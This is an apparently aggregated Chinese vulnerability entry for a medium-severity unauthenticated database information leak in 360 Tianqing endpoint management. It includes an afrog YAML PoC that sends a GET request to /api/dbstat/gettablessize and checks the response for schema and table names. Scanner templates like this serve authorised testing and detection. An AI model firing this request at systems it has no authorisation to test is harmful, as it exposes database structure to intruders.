---
title: '360tianqing-gettablessize-database-info-leakage: 360天擎 gettablessize 数据库信息泄露漏洞'
cve: ''
severity: 中危
type: ''
vendor: ''
product: 360天擎
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/360tianqing-gettablessize-database-info-leakage.yaml
biupoc_url: https://poc.biu.life/ti/85k9_BQGQ7QBPilYNmpPf9bDywbp8PzK6nhwCWT38cfQBD95Lvtb3tA8M_LOoHEpfZbCmxCPSupQne0rDHxXpjPvbnYfCk6jh0UpSyCxP2rRvROIiZF7XGSeV2g-UqG71_HAh0lB5vQllKut5i7R6ceQpg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/360%E5%A4%A9%E6%93%8E-gettablessize-%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- http://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E5%A4%A9%E6%93%8E/%E5%A4%A9%E6%93%8E%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E6%93%8E/360%E5%A4%A9%E6%93%8E%20-%20%E6%9C%AA%E6%8E%88%E6%9D%83%E4%B8%8Esql%E6%B3%A8%E5%85%A5.md
- https://blog.csdn.net/zkaqlaoniao/article/details/133787651
- https://www.cnblogs.com/haidragon/p/16841486.html
- https://cn-sec.com/archives/2113328.html
- https://github.com/adminlove520/pocWiki/blob/main/360%20%E6%96%B0%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
---

# 360tianqing-gettablessize-database-info-leakage: 360天擎 gettablessize 数据库信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/85k9_BQGQ7QBPilYNmpPf9bDywbp8PzK6nhwCWT38cfQBD95Lvtb3tA8M_LOoHEpfZbCmxCPSupQne0rDHxXpjPvbnYfCk6jh0UpSyCxP2rRvROIiZF7XGSeV2g-UqG71_HAh0lB5vQllKut5i7R6ceQpg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：360天擎
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

360天擎 存在未授权越权访问，造成敏感信息泄露 title="360新天擎" app="360天擎终端安全管理系统"

## PoC

```yaml
id: 360tianqing-gettablessize-database-info-leakage

info:
  name: 360天擎 gettablessize 数据库信息泄露漏洞
  author: daffainfo,你是猪
  severity: medium
  verified: true
  description: |-
    360天擎 存在未授权越权访问，造成敏感信息泄露 title="360新天擎" app="360天擎终端安全管理系统"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/360%E5%A4%A9%E6%93%8E%20gettablessize%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
  tags: 360tianqing,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /api/dbstat/gettablessize
    expression: response.status == 200 && response.body.bcontains(b'"schema_name":') && response.body.bcontains(b'"reason":') && response.body.bcontains(b'"table_name":')
expression: r0()
```

独立文件：[`pocs/2025/2025_360tianqing-gettablessize-database-info-leakage-360天擎-gettablessize-数据库信息泄露漏洞.yaml`](../../pocs/2025/2025_360tianqing-gettablessize-database-info-leakage-360天擎-gettablessize-数据库信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/360tianqing-gettablessize-database-info-leakage.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/360%E5%A4%A9%E6%93%8E-gettablessize-%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- http://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E5%A4%A9%E6%93%8E/%E5%A4%A9%E6%93%8E%20%E6%95%B0%E6%8D%AE%E5%BA%93%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E6%93%8E/360%E5%A4%A9%E6%93%8E%20-%20%E6%9C%AA%E6%8E%88%E6%9D%83%E4%B8%8Esql%E6%B3%A8%E5%85%A5.md
- https://blog.csdn.net/zkaqlaoniao/article/details/133787651
- https://www.cnblogs.com/haidragon/p/16841486.html
- https://cn-sec.com/archives/2113328.html
- https://github.com/adminlove520/pocWiki/blob/main/360%20%E6%96%B0%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
